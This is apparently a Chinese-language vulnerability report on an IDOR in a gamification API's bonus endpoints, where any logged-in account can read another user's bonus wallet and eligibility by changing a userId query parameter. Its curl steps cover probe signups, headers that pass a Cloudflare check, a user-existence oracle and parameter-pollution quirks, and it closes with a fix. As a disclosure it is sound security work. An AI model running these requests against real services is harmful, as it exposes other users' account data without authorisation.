# gamification /api/v1/user/bonus/*：userId 取自 query，token 只验「登录」不验「归属」

同一服务上 `vip/info/` 的零鉴权 userId IDOR 见 kb#28840；本条是**带会话**的另一组奖金端点，影响面是奖金钱包/资格（资产类数据）。

## 0. 前置

1. 任意一个可用生产 accessToken：
   ```bash
   curl -sk --noproxy '*' -X POST 'https://api.<主域>/api/v1/user/signup' \
     -H 'Content-Type: application/json' -H 'Origin: https://www.<主域>' -H 'Referer: https://www.<主域>/' \
     -d '{"email":"probe<ts>@gmail.com","password":"Probe!Passw0rd#<ts>","phone":"139<8位唯一数字>","firstName":"Qa","lastName":"Probe","currency":"USD","dateOfBirth":"1990-01-01"}'
   # → 200，data.accessToken=JWT，data.result.id=<users.id>，emailVerificationRequired=false
   ```
   **phone 必须每次唯一**，复用会 409 USER_EXISTS。
2. 请求头必须同时带 `Origin: https://www.<主域>` 与 `Referer: https://www.<主域>/`，否则 Cloudflare 403（4559B 挑战页）。
3. 直连 `--noproxy '*'`，串行间隔 ≥3s。

## 1. 基线（自证 token 有效 + 归属确实按 id 查）

```bash
H='https://gamification.<主域>'; A='<自己的 accessToken>'
curl -sk --noproxy '*' -H "Authorization: Bearer $A" \
  -H "Origin: https://www.<主域>" -H "Referer: https://www.<主域>/" \
  "$H/api/v1/user/bonus/bonuses?userId=<自己的 users.id>"
# → 200/68B {"data":{"pageNo":1,"limit":10,"bonuses":[],"totalBonuses":0},"errors":[]}
```

## 2. 主判据：只改 query userId

```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $A" \
  -H "Origin: https://www.<主域>" -H "Referer: https://www.<主域>/" \
  "$H/api/v1/user/bonus/bonuses?userId=<victim_id>"
# → 200/5214B
# {"data":{"pageNo":1,"limit":10,"bonuses":[{"id":17557,"bonusId":282,
#   "internalBonusName":"25 Free Spins on registration","currency":"USDC",
#   "bonusAmount":"0.00000000","remainingAmount":"0.00000000",
#   "allowedGameIds":[...],"createdAt":"..."}],"totalBonuses":1},"errors":[]}
```

资格列表同法：

```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $A" \
  -H "Origin: https://www.<主域>" -H "Referer: https://www.<主域>/" \
  "$H/api/v1/user/bonus/eligible?userId=<victim_id>"
# → 200/7097B {"data":{"success":true,"limit":9007199254740991,"totalCount":2,...}}
```

## 3. 决定性对照（排除「victim_id 恰好是我自己」）

- 另一独立 signup 账号（users.id 不同）持自己的 token 打同一个 victim_id → 响应**逐字节相同**；
- 两个账号查自己 → 都是空钱包；查自己的 userDetails.id 也空 ⇒ **不是「任意数字都出数据」**，必须命中真实 user_id。

## 4. 阴性/根因对照

| 请求 | 响应 | 结论 |
|---|---|---|
| `?userId=999999999` | 200/64B `{"success":false,"error":"User not found"}` | 端点真按 userId 查用户，可当存在性 oracle |
| 不带 userId | 500/308B `Handler GetActiveBonusWalletsHandler failed: WHERE parameter "user_id" has invalid "undefined" value` | userId 直接进 ORM/SQL WHERE，且无 token→userId 绑定 |
| `?userId=` / `?userId=abc` | 500/295B 同类 | 同上 |

参数解析细节：`?userId=1&userId=25581` 取后者（末值优先）；`?userId[]=25581` 数组型也被接受（宽松类型转换，可作 ORM 类型混淆面）。

## 5. 边界（如实）

- **读**面已实证跨用户读取他人奖金资产与资格。
- **写**面未验证：`POST /api/v1/user/bonus/claim` 传不存在的 bonusId 一律 404 RESOURCE_NOT_FOUND（未进入归属判断），tournament/join 同。为避免真实领取他人奖励，本轮未对存在的 bonusId 发起写请求；这是下一步验证点。
- 空列表 ≠ 用户不存在：部分真实 userId 也返回空（无奖金），判存在性要用 `/eligible` 的 `User not found`。

## 6. 修复

服务端从会话解析 userId，禁止客户端传；若必须支持管理面查询，单独加角色校验与审计。